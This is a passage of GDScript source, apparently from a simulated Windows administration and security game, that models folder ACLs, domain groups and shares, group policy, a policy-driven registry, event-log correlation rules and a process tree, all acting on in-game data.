		var volumes: Array = []
		for v in storage_volumes:
			if String(v["disk"]) != String(d["disk"]):
				continue
			var copy: Dictionary = (v as Dictionary).duplicate(true)
			var usage := volume_usage(v)
			copy["used_gb"] = usage["used"]
			copy["free_gb"] = usage["free"]
			copy["percent"] = usage["percent"]
			volumes.append(copy)
		var copy_disk: Dictionary = (d as Dictionary).duplicate(true)
		copy_disk["volumes"] = volumes
		if String(d["health"]) != "Healthy":
			copy_disk["health"] = "Warning"
		out.append(copy_disk)
	return out

func folder_acl(path: String) -> Array:
	var out: Array = []
	var defaults := [
		{"principal": "Administrators", "level": "Full control", "allow": true, "inherited": true},
		{"principal": "SYSTEM", "level": "Full control", "allow": true, "inherited": true},
		{"principal": "Users", "level": "Read & execute", "allow": true, "inherited": true},
	]
	if path.begins_with("/Documents/Clients"):
		defaults.append({"principal": "helpdesk", "level": "Read", "allow": true, "inherited": false})
	if path == "/Recycle Bin":
		defaults.append({"principal": String(username), "level": "Modify", "allow": true, "inherited": false})
	for entry in defaults:
		out.append(entry)
	var raw = acl_overrides.get(path)
	if typeof(raw) == TYPE_ARRAY:
		for entry in raw:
			if typeof(entry) != TYPE_DICTIONARY:
				continue
			var principal := String((entry as Dictionary).get("principal", ""))
			var replaced := false
			for i in range(out.size()):
				if String((out[i] as Dictionary).get("principal", "")) == principal:
					out[i] = (entry as Dictionary).duplicate(true)
					replaced = true
					break
			if not replaced:
				out.append((entry as Dictionary).duplicate(true))
	return out

func set_acl_entry(path: String, principal: String, level: String, allow: bool = true) -> bool:
	if not ACL_LEVELS.has(level) or resolve(path).is_empty():
		return false
	if not can("admin", "/") and not bool(effective_rights(path).get("admin", false)):
		deny("admin", path)
		return false
	if principal.strip_edges() == "":
		return false
	var entries: Array = []
	var raw = acl_overrides.get(path)
	if typeof(raw) == TYPE_ARRAY:
		entries = (raw as Array).duplicate(true)
	var replaced := false
	for i in range(entries.size()):
		if String((entries[i] as Dictionary).get("principal", "")) == principal:
			entries[i] = {"principal": principal, "level": level, "allow": allow, "inherited": false}
			replaced = true
	if not replaced:
		entries.append({"principal": principal, "level": level, "allow": allow, "inherited": false})
	acl_overrides[path] = entries
	log_event("Security", 4670, "Warning", machine_name, "Permissions on " + path + " were changed: " + principal + " " + ("allowed" if allow else "denied") + " " + level.to_lower() + ".", true)
	storage_changed.emit()
	return true

func remove_acl_entry(path: String, principal: String) -> bool:
	if not can("admin", "/") and not bool(effective_rights(path).get("admin", false)):
		deny("admin", path)
		return false
	var raw = acl_overrides.get(path)
	if typeof(raw) != TYPE_ARRAY:
		return false
	var kept: Array = []
	var removed := false
	for entry in raw:
		if typeof(entry) != TYPE_DICTIONARY:
			continue
		if String((entry as Dictionary).get("principal", "")) == principal:
			removed = true
			continue
		kept.append(entry)
	if not removed:
		return false
	acl_overrides[path] = kept
	storage_changed.emit()
	return true

func acl_text(path: String) -> String:
	var parts: Array = []
	for entry in folder_acl(path):
		parts.append(String(entry["principal"]) + " " + ("Allow" if bool(entry["allow"]) else "Deny") + " " + String(entry["level"]))
	return "; ".join(PackedStringArray(parts))

# --- Effective permissions -----------------------------------------------
# ACLs, group membership and the signed-in account resolve to a set of rights
# here, and every file, process and administrative operation asks this engine
# before it acts. The interface reads the same answers it enforces.
const RIGHTS := ["read", "traverse", "write", "delete", "execute", "admin"]
const RIGHTS_LABEL := {
	"read": "Read",
	"traverse": "Traverse directory",
	"write": "Modify",
	"delete": "Delete",
	"execute": "Execute",
	"admin": "Administrative",
}
const LEVEL_RIGHTS := {
	"Full control": ["read", "traverse", "write", "delete", "execute", "admin"],
	"Modify": ["read", "traverse", "write", "delete", "execute"],
	"Read & execute": ["read", "traverse", "execute"],
	"Read": ["read", "traverse"],
	"Write": ["write", "traverse"],
}
var last_denial := ""
var denial_count := 0
var denied_paths: Array = []

func account_principals(account_name: String) -> Array:
	var out: Array = [account_name]
	for group in groups_for_account(account_name):
		if not out.has(group):
			out.append(group)
	# Domain groups are principals too, so a share rule and a folder ACL see the
	# same membership the domain page shows.
	for group in domain_groups_for(account_name):
		if not out.has(group):
			out.append(group)
	if account_name == "SYSTEM":
		out.append("Administrators")
	return out

func acl_chain(path: String) -> Array:
	var out: Array = ["/"]
	var current := ""
	for part in path.trim_prefix("/").split("/", false):
		current += "/" + String(part)
		if not out.has(current):
			out.append(current)
	return out

# Allow entries grant, deny entries always win, and an explicit entry on a child
# replaces the same principal's inherited entry.
func effective_rights(path: String, account_name: String = "") -> Dictionary:
	var who := account_name if account_name != "" else session_user()
	var rights: Dictionary = {}
	for right in RIGHTS:
		rights[right] = false
	var principals := account_principals(who)
	if principals.has("Administrators") or who == "SYSTEM":
		for right in RIGHTS:
			rights[right] = true
		return rights
	var denied: Dictionary = {}
	for node_path in acl_chain(path):
		for raw in folder_acl(node_path):
			var entry: Dictionary = raw
			if not principals.has(String(entry.get("principal", ""))):
				continue
			var grants: Array = LEVEL_RIGHTS.get(String(entry.get("level", "")), [])
			if not bool(entry.get("allow", true)):
				for right in grants:
					denied[right] = true
				continue
			for right in grants:
				rights[right] = true
	for right in RIGHTS:
		if denied.has(right):
			rights[right] = false
	return rights

func can(action: String, path: String = "/", account_name: String = "") -> bool:
	if is_sandbox():
		return true
	if accounts.is_empty():
		return true
	var who := account_name if account_name != "" else session_user()
	if action == "admin":
		return is_admin_account(who)
	var rights := effective_rights(path, who)
	return bool(rights.get(action, false))

# Every refusal is recorded as a security audit event, so repeated denials show
# up in Event Viewer and in the correlation rules.
func deny(action: String, path: String = "/") -> String:
	var who := session_user()
	denial_count += 1
	last_denial = "Access is denied: " + who + " does not have " + action + " permission on " + path + "."
	if not denied_paths.has(path):
		denied_paths.append(path)
	while denied_paths.size() > 12:
		denied_paths.pop_front()
	log_event("Security", 4656, "Warning", machine_name, "A handle to an object was requested with denied access. Account: " + who + ". Object: " + path + ". Required: " + action + ".", false)
	return last_denial

func consume_denial() -> String:
	var text := last_denial
	last_denial = ""
	return text

func rights_summary(path: String, account_name: String = "") -> String:
	var granted: Array = []
	var rights := effective_rights(path, account_name)
	for right in RIGHTS:
		if bool(rights.get(right, false)):
			granted.append(String(RIGHTS_LABEL.get(right, right)))
	if granted.is_empty():
		return "No access"
	return ", ".join(PackedStringArray(granted))

# --- Domain, shares and group policy ------------------------------------
# The domain is the other half of the permission engine. A share is gated by
# the group that owns it, then by the folder's own ACL, then by any policy
# linked to the server. Nothing here is a second file tree.
const DOMAIN_GROUP_NAMES := ["Domain Users", "Finance", "IT Operations", "Server Operators"]
const SHARE_LEVELS := ["Read", "Change", "Full"]
const SHARE_LEVEL_RIGHTS := {
	"Read": ["read", "traverse"],
	"Change": ["read", "traverse", "write", "delete"],
	"Full": ["read", "traverse", "write", "delete", "execute", "admin"],
}
const SHARE_ROOT := "/Shares"
var domain_groups: Array = []
var domain_users: Array = []
var domain_ous: Array = []
var group_policies: Array = []
var shares: Array = []
var drive_mappings: Array = []
var share_sessions: Array = []
var share_seq := 0
var password_policy: Dictionary = {}

func _file_server_host() -> Dictionary:
	for raw in hosts:
		var host: Dictionary = raw
		if String(host.get("role", "")).to_lower().contains("file server"):
			return host
	return {}

func _build_domain() -> void:
	if not domain_groups.is_empty():
		return
	domain_ous = [
		{"name": "VANTA", "path": "DC=" + domain.replace(".", ",DC="), "parent": ""},
		{"name": "Workstations", "path": "OU=Workstations,DC=" + domain.replace(".", ",DC="), "parent": "VANTA"},
		{"name": "Servers", "path": "OU=Servers,DC=" + domain.replace(".", ",DC="), "parent": "VANTA"},
		{"name": "Finance", "path": "OU=Finance,DC=" + domain.replace(".", ",DC="), "parent": "VANTA"},
	]
	domain_users = [
		{"name": username, "full": user_name, "title": "Security analyst", "department": "IT Operations", "enabled": true, "last": "Today 08:52"},
		{"name": "r.okada", "full": "Rae Okada", "title": "Finance controller", "department": "Finance", "enabled": true, "last": "Today 09:06"},
		{"name": "a.mensah", "full": "Amara Mensah", "title": "Accounts payable", "department": "Finance", "enabled": true, "last": "Yesterday 17:21"},
		{"name": "helpdesk", "full": "IT Helpdesk", "title": "Tier 1 support", "department": "IT Operations", "enabled": true, "last": "Today 09:14"},
	]
	domain_groups = [
		{"name": "Domain Users", "description": "Every domain account", "members": [username, "r.okada", "a.mensah", "helpdesk"], "parents": []},
		{"name": "Finance", "description": "Close, payroll and forecasts", "members": ["r.okada", "a.mensah"], "parents": ["Domain Users"]},
		{"name": "IT Operations", "description": "Server and workstation administration", "members": [username, "helpdesk"], "parents": ["Domain Users"]},
		{"name": "Server Operators", "description": "Member server maintenance", "members": ["helpdesk"], "parents": ["Domain Users"]},
	]
	password_policy = {"min_length": 8, "lockout_threshold": LOGON_FAILURE_LIMIT, "lockout_minutes": 3, "max_age_days": PASSWORD_EXPIRY_DAYS, "complexity": true}
	# The folder under the share grants the owning group, so a share permission
	# and a folder permission are two separate gates on the same path.
	if not acl_overrides.has(SHARE_ROOT + "/Finance"):
		acl_overrides[SHARE_ROOT + "/Finance"] = [
			{"principal": "Finance", "level": "Modify", "allow": true, "inherited": false},
		]
	if not acl_overrides.has(SHARE_ROOT + "/Public"):
		acl_overrides[SHARE_ROOT + "/Public"] = [
			{"principal": "Domain Users", "level": "Read", "allow": true, "inherited": false},
		]
	var server := _file_server_host()
	var server_name := String(server.get("hostname", "fs-01"))
	shares = [
		{"host": server_name, "name": "Finance", "path": SHARE_ROOT + "/Finance", "group": "Finance", "level": "Change", "comment": "Close checklists, payroll and forecasts"},
		{"host": server_name, "name": "Public", "path": SHARE_ROOT + "/Public", "group": "Domain Users", "level": "Read", "comment": "Handbook and templates for every account"},
	]
	group_policies = [
		{"name": "Server baseline", "ou": "Servers", "setting": "SMB signing", "value": "Required", "enabled": true, "description": "Server Message Block connections must be signed."},
		{"name": "Share access restriction", "ou": "Servers", "setting": "Share access", "value": "Finance", "enabled": false, "description": "Only the named group may open a share on these servers."},
		{"name": "Workstation screen lock", "ou": "Workstations", "setting": "Screen saver timeout", "value": "600", "enabled": true, "description": "A workstation locks itself after ten idle minutes."},
	]
	# A pack can publish its own shares, groups and policies. The rows above stay
	# as the fallback, so a pack without these keys still has a working domain.
	var pack_shares = pack_value("shares", [])
	if typeof(pack_shares) == TYPE_ARRAY and not (pack_shares as Array).is_empty():
		shares = (pack_shares as Array).duplicate(true)
	var pack_groups = pack_value("domain_groups", [])
	if typeof(pack_groups) == TYPE_ARRAY and not (pack_groups as Array).is_empty():
		domain_groups = (pack_groups as Array).duplicate(true)
	var pack_policies = pack_value("group_policies", [])
	if typeof(pack_policies) == TYPE_ARRAY and not (pack_policies as Array).is_empty():
		group_policies = (pack_policies as Array).duplicate(true)

func domain_group_by_name(group_name: String) -> Dictionary:
	for raw in domain_groups:
		var group: Dictionary = raw
		if String(group.get("name", "")).to_lower() == group_name.strip_edges().to_lower():
			return group
	return {}

func domain_groups_for(account_name: String) -> Array:
	if domain_groups.is_empty():
		return []
	var out: Array = []
	var seen: Dictionary = {}
	var queue: Array = []
	for raw in domain_groups:
		var group: Dictionary = raw
		if (group.get("members", []) as Array).has(account_name):
			queue.append(String(group.get("name", "")))
	while not queue.is_empty():
		var name := String(queue.pop_front())
		if name == "" or seen.has(name):
			continue
		seen[name] = true
		out.append(name)
		var group := domain_group_by_name(name)
		for parent in (group.get("parents", []) as Array):
			if not seen.has(String(parent)) and not domain_group_by_name(String(parent)).is_empty():
				queue.append(String(parent))
	return out

func add_domain_member(group_name: String, account_name: String) -> String:
	var group := domain_group_by_name(group_name)
	if group.is_empty():
		return "No domain group named " + group_name + "."
	if account_name.strip_edges() == "":
		return "Choose an account first."
	if not can("admin", "/"):
		return deny("admin", "/")
	var members: Array = group["members"]
	if members.has(account_name):
		return ""
	members.append(account_name)
	log_event("Security", 4728, "Information", "dc-01", account_name + " was added to the domain group " + group_name + ".", true)
	accounts_changed.emit()
	return ""

func remove_domain_member(group_name: String, account_name: String) -> String:
	var group := domain_group_by_name(group_name)
	if group.is_empty():
		return "No domain group named " + group_name + "."
	if not can("admin", "/"):
		return deny("admin", "/")
	var members: Array = group["members"]
	if not members.has(account_name):
		return ""
	members.erase(account_name)
	log_event("Security", 4732, "Warning", "dc-01", account_name + " was removed from the domain group " + group_name + ".", true)
	accounts_changed.emit()
	return ""

func host_ou(hostname: String) -> String:
	var host := host_by_name(hostname)
	var role := String(host.get("role", "")).to_lower()
	if role.contains("workstation"):
		return "Workstations"
	if String(host.get("hostname", "")).to_lower() == machine_name.to_lower():
		return "Workstations"
	return "Servers"

func joined_computers() -> Array:
	_build_cyber()
	var out: Array = []
	for raw in hosts:
		var host: Dictionary = raw
		var role := String(host.get("role", "")).to_lower()
		if not String(host.get("os", "")).contains("Windows"):
			continue
		if role.contains("gateway") or role.contains("firewall"):
			continue
		var name := String(host["hostname"])
		var applied: Array = []
		for raw_policy in group_policies:
			var policy: Dictionary = raw_policy
			if bool(policy.get("enabled", true)) and String(policy.get("ou", "")) == host_ou(name):
				applied.append(String(policy.get("name", "")))
		out.append({"hostname": name, "ip": String(host["ip"]), "role": String(host["role"]), "ou": host_ou(name), "policies": applied})
	return out

func policy_hosts(policy_name: String) -> Array:
	var policy: Dictionary = {}
	for raw in group_policies:
		if String((raw as Dictionary).get("name", "")) == policy_name:
			policy = raw
	if policy.is_empty():
		return []
	# The link is the OU, not the enabled flag: a disabled policy still applies to
	# its computers, it just does not take effect until it is enabled.
	var out: Array = []
	for raw in joined_computers():
		var host: Dictionary = raw
		if String(host.get("ou", "")) == String(policy.get("ou", "")):
			out.append(String(host["hostname"]))
	return out

func set_group_policy_enabled(policy_name: String, enabled: bool) -> bool:
	if not can("admin", "/"):
		deny("admin", "/")
		return false
	for raw in group_policies:
		var policy: Dictionary = raw
		if String(policy.get("name", "")) != policy_name:
			continue
		policy["enabled"] = enabled
		log_event("Policy", 4739, "Information", "dc-01", "Group Policy " + policy_name + " was " + ("enabled" if enabled else "disabled") + " for OU " + String(policy.get("ou", "")) + ".", true)
		settings_changed.emit()
		return true
	return false

# A policy linked to a server can restrict which group may open a share there.
func share_policy_for(hostname: String) -> String:
	for raw in group_policies:
		var policy: Dictionary = raw
		if not bool(policy.get("enabled", true)) or String(policy.get("setting", "")) != "Share access":
			continue
		if not policy_hosts(String(policy.get("name", ""))).has(hostname):
			continue
		return String(policy.get("value", ""))
	return ""

func share_by_unc(unc: String) -> Dictionary:
	var text := unc.strip_edges().replace("/", "\\").trim_prefix("\\")
	var parts := text.split("\\", false)
	if parts.size() < 2:
		return {}
	var host_name := String(parts[0]).to_lower()
	var share_name := String(parts[1]).to_lower()
	for raw in shares:
		var share: Dictionary = raw
		if String(share.get("host", "")).to_lower() == host_name and String(share.get("name", "")).to_lower() == share_name:
			return share
	return {}

func share_unc(share: Dictionary) -> String:
	return "\\\\" + String(share.get("host", "")) + "\\" + String(share.get("name", ""))

func share_rows() -> Array:
	_build_cyber()
	var out: Array = []
	for raw in shares:
		var share: Dictionary = raw
		var copy: Dictionary = (share as Dictionary).duplicate(true)
		copy["unc"] = share_unc(share)
		copy["access"] = share_effective(String(copy["unc"]))
		out.append(copy)
	return out

func share_level_allows(level: String, right: String) -> bool:
	return (SHARE_LEVEL_RIGHTS.get(level, []) as Array).has(right)

# The whole chain in one place: account, domain and local groups, the share's
# own permission, the server policy, then the folder ACL.
func share_effective(unc: String, account_name: String = "") -> Dictionary:
	_build_cyber()
	var who := account_name if account_name != "" else session_user()
	var share := share_by_unc(unc)
	if share.is_empty():
		return {"allowed": false, "reason": "No share named " + unc + " is published.", "share_level": "None", "filesystem": "None", "path": ""}
	var host_name := String(share.get("host", ""))
	var host := host_by_name(host_name)
	if host.is_empty():
		return {"allowed": false, "reason": host_name + " is not on the network, so the share cannot be opened.", "share_level": "None", "filesystem": "None", "path": String(share.get("path", ""))}
	if is_host_isolated(host_name):
		return {"allowed": false, "reason": host_name + " is isolated from the network; the share is unreachable.", "share_level": "None", "filesystem": "None", "path": String(share.get("path", ""))}
	var principals := account_principals(who)
	var level := String(share.get("level", "Read"))
	var owner_group := String(share.get("group", ""))
	var path := String(share.get("path", ""))
	var rights: Array = SHARE_LEVEL_RIGHTS.get(level, [])
	var fs_rights := effective_rights(path, who)
	var fs_level := "Read" if bool(fs_rights.get("read", false)) else "None"
	if bool(fs_rights.get("write", false)):
		fs_level = "Change"
	if bool(fs_rights.get("admin", false)):
		fs_level = "Full"
	var base := {"share_level": level, "filesystem": fs_level, "path": path, "host": host_name, "name": String(share.get("name", "")), "rights": rights, "group": owner_group}
	var restricted := share_policy_for(host_name)
	if restricted != "" and not principals.has(restricted):
		base["allowed"] = false
		base["reason"] = "Group Policy on " + host_name + " allows only the " + restricted + " group to open a share; " + who + " is not in it."
		return base
	if not principals.has(owner_group):
		base["allowed"] = false
		base["reason"] = "The share permission belongs to the " + owner_group + " group; " + who + " is not in it."
		return base
	if not bool(fs_rights.get("read", false)):
		base["allowed"] = false
		base["reason"] = "The folder ACL on " + path + " does not grant Read to " + who + "."
		return base
	base["allowed"] = true
	base["reason"] = ""
	return base

func share_files(unc: String) -> Array:
	var access := share_effective(unc)
	if not bool(access.get("allowed", false)):
		last_denial = String(access.get("reason", "Access is denied."))
		return []
	return children_of(String(access.get("path", "")))

func read_share_file(unc: String, relative: String, account_name: String = "") -> String:
	var access := share_effective(unc, account_name)
	if not bool(access.get("allowed", false)):
		deny("read", unc.trim_suffix("\\") + "\\" + relative)
		return ""
	return read_file(String(access.get("path", "")) + "/" + relative)

func map_drive(letter: String, unc: String) -> String:
	var clean := letter.strip_edges().to_upper()
	if not clean.ends_with(":"):
		clean += ":"
	if clean.length() != 2 or not "ABCDEFGHIJKLMNOPQRSTUVWXYZ".contains(clean.substr(0, 1)):
		return "The drive letter must be one letter, like Z:"
	var access := share_effective(unc)
	if not bool(access.get("allowed", false)):
		last_denial = String(access.get("reason", "Access is denied."))
		return last_denial
	for i in range(drive_mappings.size() - 1, -1, -1):
		if String((drive_mappings[i] as Dictionary).get("letter", "")) == clean:
			drive_mappings.remove_at(i)
	drive_mappings.append({"letter": clean, "unc": unc.strip_edges()})
	share_seq += 1
	share_sessions.append({"id": "S-%02d" % share_seq, "unc": unc.strip_edges(), "user": session_user(), "opened": sim_clock_text(), "files": []})
	log_event("Security", 5140, "Information", machine_name, "A network share " + unc.strip_edges() + " was mapped as " + clean + " by " + session_user() + ".", true)
	files_changed.emit("/")
	return ""

func unmap_drive(letter: String) -> bool:
	var clean := letter.strip_edges().to_upper()
	if not clean.ends_with(":"):
		clean += ":"
	var kept: Array = []
	var removed := false
	for raw in drive_mappings:
		if String((raw as Dictionary).get("letter", "")) == clean:
			removed = true
			continue
		kept.append(raw)
	if not removed:
		return false
	drive_mappings = kept
	log_event("Security", 5141, "Information", machine_name, "The network drive " + clean + " was disconnected by " + session_user() + ".", true)
	return true

func create_share(host_name: String, share_name: String, path: String, group_name: String, level: String) -> String:
	if not can("admin", "/"):
		return deny("admin", "/")
	if host_by_name(host_name).is_empty():
		return "No machine named " + host_name + " on the network."
	if share_name.strip_edges() == "":
		return "A share needs a name."
	if not path.begins_with(SHARE_ROOT + "/"):
		return "A share path must sit under " + SHARE_ROOT + "."
	if resolve(path).is_empty() or resolve(path).get("type", "") != "folder":
		return "No folder at " + path + " to publish."
	if domain_group_by_name(group_name).is_empty():
		return "No domain group named " + group_name + "."
	if not SHARE_LEVELS.has(level):
		return "The share permission must be Read, Change or Full."
	for raw in shares:
		var existing: Dictionary = raw
		if String(existing.get("host", "")).to_lower() == host_name.to_lower() and String(existing.get("name", "")).to_lower() == share_name.strip_edges().to_lower():
			return "That server already publishes a share named " + share_name.strip_edges() + "."
	shares.append({"host": host_name, "name": share_name.strip_edges(), "path": path, "group": group_name, "level": level, "comment": "Created by " + session_user()})
	log_event("Security", 5142, "Information", host_name, "Share " + share_name.strip_edges() + " was published on " + path + " for the " + group_name + " group.", true)
	storage_changed.emit()
	return ""

func delete_share(share_name: String, host_name: String = "") -> String:
	if not can("admin", "/"):
		return deny("admin", "/")
	var kept: Array = []
	var removed := false
	for raw in shares:
		var share: Dictionary = raw
		var host_match: bool = host_name == "" or String(share.get("host", "")).to_lower() == host_name.to_lower()
		if host_match and String(share.get("name", "")).to_lower() == share_name.strip_edges().to_lower():
			removed = true
			continue
		kept.append(raw)
	if not removed:
		return "No share named " + share_name.strip_edges() + "."
	shares = kept
	log_event("Security", 5143, "Warning", "dc-01", "The share " + share_name.strip_edges() + " was removed.", true)
	storage_changed.emit()
	return ""

func share_session_rows() -> Array:
	var out: Array = []
	for raw in share_sessions:
		out.append((raw as Dictionary).duplicate(true))
	return out

# Application execution is a right on the install tree, not a hidden switch.
const TASK_MANAGER_POLICY := "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\System"
const PROGRAM_FILES := "/Program Files"

func can_launch_app(app_id: String) -> bool:
	# Sandbox mode is the one place where the machine's own rules are not the
	# point: the player is meant to be able to break anything and reset it.
	if is_sandbox():
		return true
	if app_id == "taskmgr" and registry_dword(TASK_MANAGER_POLICY, "DisableTaskMgr", 0) == 1:
		last_denial = "Task Manager has been disabled by your administrator."
		log_event("Security", 4656, "Warning", machine_name, "Task Manager was blocked by policy.", false)
		return false
	if not can("execute", PROGRAM_FILES):
		deny("execute", PROGRAM_FILES)
		return false
	return true

# --- Registry ------------------------------------------------------------
# A small but real registry: policy values here change what the shell and the
# service control manager actually do.
const REG_EXPLORER := "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer"
const REG_TSCONFIG := "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server"
const REG_SERVICES := "HKLM\\SYSTEM\\CurrentControlSet\\Services"
const REG_RUN := "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"
const REG_VALUE_TYPES := ["String", "DWORD"]
var registry: Dictionary = {}

func _build_registry() -> void:
	if not registry.is_empty():
		return
	registry = {
		TASK_MANAGER_POLICY: {
			"DisableTaskMgr": {"type": "DWORD", "data": "0"},
		},
		REG_EXPLORER: {
			"NoDesktopIcons": {"type": "DWORD", "data": "0"},
		},
		REG_TSCONFIG: {
			"fDenyTSConnections": {"type": "DWORD", "data": "1"},
		},
		REG_SERVICES + "\\VantaEDR": {"Start": {"type": "DWORD", "data": "2"}},
		REG_SERVICES + "\\VantaAgent": {"Start": {"type": "DWORD", "data": "2"}},
		REG_SERVICES + "\\VantaVPN": {"Start": {"type": "DWORD", "data": "2"}},
		REG_SERVICES + "\\Spooler": {"Start": {"type": "DWORD", "data": "2"}},
		REG_SERVICES + "\\wuauserv": {"Start": {"type": "DWORD", "data": "3"}},
		"HKLM\\SOFTWARE\\VANTA\\Agent": {
			"Server": {"type": "String", "data": "https://agent.vanta.local"},
			"Enrollment": {"type": "String", "data": "enrolled"},
		},
		REG_RUN: {
			"VANTA Agent": {"type": "String", "data": "C:\\Program Files\\VANTA\\Agent\\VANTA-Agent.exe"},
			"OneDrive": {"type": "String", "data": "C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe"},
		},
	}

func registry_keys() -> Array:
	var out: Array = registry.keys()
	out.sort()
	return out

func registry_values(key: String) -> Dictionary:
	var raw = registry.get(key)
	if typeof(raw) != TYPE_DICTIONARY:
		return {}
	var values: Dictionary = raw
	return values

func registry_dword(key: String, value_name: String, fallback: int) -> int:
	var values := registry_values(key)
	if not values.has(value_name):
		return fallback
	var entry: Dictionary = values[value_name]
	return int(String(entry.get("data", str(fallback))))

func registry_string(key: String, value_name: String, fallback: String) -> String:
	var values := registry_values(key)
	if not values.has(value_name):
		return fallback
	var entry: Dictionary = values[value_name]
	return String(entry.get("data", fallback))

func registry_value_type(key: String, value_name: String) -> String:
	var values := registry_values(key)
	if not values.has(value_name):
		return ""
	var entry: Dictionary = values[value_name]
	return String(entry.get("type", "String"))

func registry_set(key: String, value_name: String, kind: String, data: String) -> String:
	if not can("admin", "/"):
		return deny("admin", "/")
	var clean_key := key.strip_edges().trim_suffix("\\")
	var clean_name := value_name.strip_edges()
	if clean_key == "" or clean_name == "":
		return "A key path and a value name are required."
	if kind not in REG_VALUE_TYPES:
		return "That value type is not supported."
	if kind == "DWORD" and not data.strip_edges().is_valid_int():
		return "A DWORD value must be a whole number."
	var values := registry_values(clean_key).duplicate(true)
	values[clean_name] = {"type": kind, "data": data.strip_edges()}
	registry[clean_key] = values
	apply_registry()
	log_event("Security", 4657, "Information", machine_name, "A registry value was modified: " + clean_key + "\\" + clean_name + " = " + data.strip_edges() + ".", true)
	return ""

func registry_delete(key: String, value_name: String) -> String:
	if not can("admin", "/"):
		return deny("admin", "/")
	var values := registry_values(key).duplicate(true)
	if not values.has(value_name):
		return "That value does not exist."
	values.erase(value_name)
	registry[key] = values
	apply_registry()
	log_event("Security", 4657, "Information", machine_name, "A registry value was deleted: " + key + "\\" + value_name + ".", true)
	return ""

func apply_registry() -> void:
	desktop_icons_visible = registry_dword(REG_EXPLORER, "NoDesktopIcons", 0) != 1
	for raw in services:
		var service: Dictionary = raw
		var start := registry_dword(REG_SERVICES + "\\" + String(service["name"]), "Start", -1)
		match start:
			2:
				service["start"] = "Automatic"
			3:
				service["start"] = "Manual"
			4:
				service["start"] = "Disabled"
	var deny_rdp := registry_dword(REG_TSCONFIG, "fDenyTSConnections", 1)
	if deny_rdp == 0 and not service_running("TermService"):
		set_service("TermService", true)
	elif deny_rdp == 1 and service_running("TermService"):
		set_service("TermService", false)

# --- Event correlation ---------------------------------------------------
# Rules read the one event log and turn related entries into an incident, so a
# failed sign-in spree is more than a list of rows.
var correlation_seen: Dictionary = {}

func _events_named(source: String, ids: Array) -> Array:
	var out: Array = []
	for raw in event_log:
		var entry: Dictionary = raw
		if source != "" and String(entry.get("source", "")) != source:
			continue
		if not ids.is_empty() and not ids.has(int(entry.get("event_id", 0))):
			continue
		out.append(entry)
	return out

func correlation_incidents() -> Array:
	var out: Array = []
	var failed := _events_named("Security", [4625])
	var lockouts := _events_named("Security", [4740])
	if failed.size() + lockouts.size() >= 2:
		out.append({
			"id": "bruteforce",
			"title": "Repeated failed sign-ins",
			"severity": "Critical" if not lockouts.is_empty() or failed.size() >= 4 else "Warning",
			"count": failed.size() + lockouts.size(),
			"detail": "%d failed logon attempt%s and %d lockout%s on this workstation." % [failed.size(), "" if failed.size() == 1 else "s", lockouts.size(), "" if lockouts.size() == 1 else "s"],
			"sources": ["Security"],
		})
	var denied_events := _events_named("Security", [4656])
	if denied_events.size() >= 2:
		out.append({
			"id": "denials",
			"title": "Permission denials",
			"severity": "Critical" if denied_events.size() >= 5 else "Warning",
			"count": denied_events.size(),
			"detail": "%d access requests were denied; the account or ACLs do not allow the operation." % denied_events.size(),
			"sources": ["Security"],
		})
	var stopped: Array = []
	for raw in _events_named("System", [7036]):
		var message := String((raw as Dictionary).get("message", ""))
		if message.contains("stopped") and (message.contains("VANTA Endpoint") or message.contains("Defender") or message.contains("Firewall")):
			stopped.append(raw)
	if not stopped.is_empty():
		out.append({
			"id": "protection-stopped",
			"title": "Protection stopped",
			"severity": "Critical",
			"count": stopped.size(),
			"detail": "A protective service was stopped: " + String((stopped[0] as Dictionary).get("message", "")),
			"sources": ["System"],
		})
	var remote_logons: Array = []
	for raw in _events_named("Security", [4624]):
		if String((raw as Dictionary).get("message", "")).contains("remote") or String((raw as Dictionary).get("computer", "")) != machine_name:
			remote_logons.append(raw)
	var privilege_changes := _events_named("Security", [4670, 4732, 4720, 4724])
	if not remote_logons.is_empty() and not privilege_changes.is_empty():
		out.append({
			"id": "remote-privilege",
			"title": "Remote privilege change",
			"severity": "Critical",
			"count": remote_logons.size() + privilege_changes.size(),
			"detail": "Accounts, groups or permissions changed while a remote session was active.",
			"sources": ["Security"],
		})
	var crashes := _events_named("Application", [1000])
	var recoveries := _events_named("System", [7031])
	if crashes.size() + recoveries.size() >= 2:
		out.append({
			"id": "crash-loop",
			"title": "Repeated process failures",
			"severity": "Warning",
			"count": crashes.size() + recoveries.size(),
			"detail": "%d application fault%s and %d service recovery action%s." % [crashes.size(), "" if crashes.size() == 1 else "s", recoveries.size(), "" if recoveries.size() == 1 else "s"],
			"sources": ["Application", "System"],
		})
	var blocked_starts := _events_named("System", [7000])
	if not blocked_starts.is_empty():
		out.append({
			"id": "service-start-failed",
			"title": "Service failed to start",
			"severity": "Warning",
			"count": blocked_starts.size(),
			"detail": String((blocked_starts[0] as Dictionary).get("message", "")),
			"sources": ["System"],
		})
	return out

func _check_correlations() -> void:
	for raw in correlation_incidents():
		var incident: Dictionary = raw
		var key := String(incident["id"])
		if correlation_seen.has(key):
			continue
		correlation_seen[key] = int(incident["count"])
		push_notification(String(incident["severity"]) + " · " + String(incident["title"]), String(incident["detail"]), "Correlation")

func correlation_count() -> int:
	return correlation_incidents().size()

# --- Process introspection ---------------------------------------------
func process_tree_rows() -> Array:
	var procs := sample_processes()
	var by_pid: Dictionary = {}
	for p in procs:
		by_pid[int(p["pid"])] = p
	var children: Dictionary = {}
	var roots: Array = []
	for p in procs:
		var parent := int(p.get("parent", 0))
		if parent == 0 or not by_pid.has(parent):
			roots.append(p)
		else:
			if not children.has(parent):
				children[parent] = []
			children[parent].append(p)
	var out: Array = []
	for root in roots:
		_append_tree_row(root, children, 0, out)
	return out

func _append_tree_row(proc: Dictionary, children: Dictionary, depth: int, out: Array) -> void:
	var row: Dictionary = proc.duplicate(true)
	row["depth"] = depth
	out.append(row)
	var kids = children.get(int(proc["pid"]), [])
	for kid in kids:
		_append_tree_row(kid, children, depth + 1, out)

func process_details(pid: int) -> Dictionary:
	var p := process_by_pid(pid)
	if p.is_empty():
		return {}
	var seed := _host_seed(str(pid))
	var parent := process_by_pid(int(p.get("parent", 0)))
